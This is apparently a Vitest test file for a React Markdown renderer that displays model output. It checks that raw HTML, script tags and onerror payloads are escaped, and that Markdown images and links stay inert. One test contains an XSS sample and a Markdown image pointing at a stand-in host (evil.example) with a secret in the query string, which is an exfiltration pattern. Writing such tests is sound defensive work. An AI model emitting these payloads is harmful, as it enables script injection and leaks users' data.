import { renderToStaticMarkup } from "react-dom/server";
import { describe, expect, it } from "vitest";
import { Markdown } from "@/app/components/Markdown";

const html = (text: string) => renderToStaticMarkup(<Markdown text={text} />);

describe("Markdown renderer (model output -> React elements)", () => {
  it("renders the supported subset", () => {
    const out = html("**Angular** and `NgRx`\n\n- one\n- two\n\n1. first");
    expect(out).toContain("<strong>Angular</strong>");
    expect(out).toContain("<code");
    expect(out).toContain("<ul");
    expect(out).toContain("<ol");
  });

  it("escapes raw HTML and scripts instead of rendering them", () => {
    const out = html('<script>alert(1)</script><img src=x onerror="alert(2)">');
    expect(out).not.toContain("<script");
    expect(out).not.toContain("<img");
    expect(out).toContain("&lt;script&gt;");
  });

  it("does not turn Markdown links or images into live elements (no data exfiltration via URLs)", () => {
    const out = html("![x](https://evil.example/log?d=secret) [click](javascript:alert(1))");
    expect(out).not.toContain("<img");
    expect(out).not.toContain("<a");
    expect(out).not.toContain('href="');
  });
});
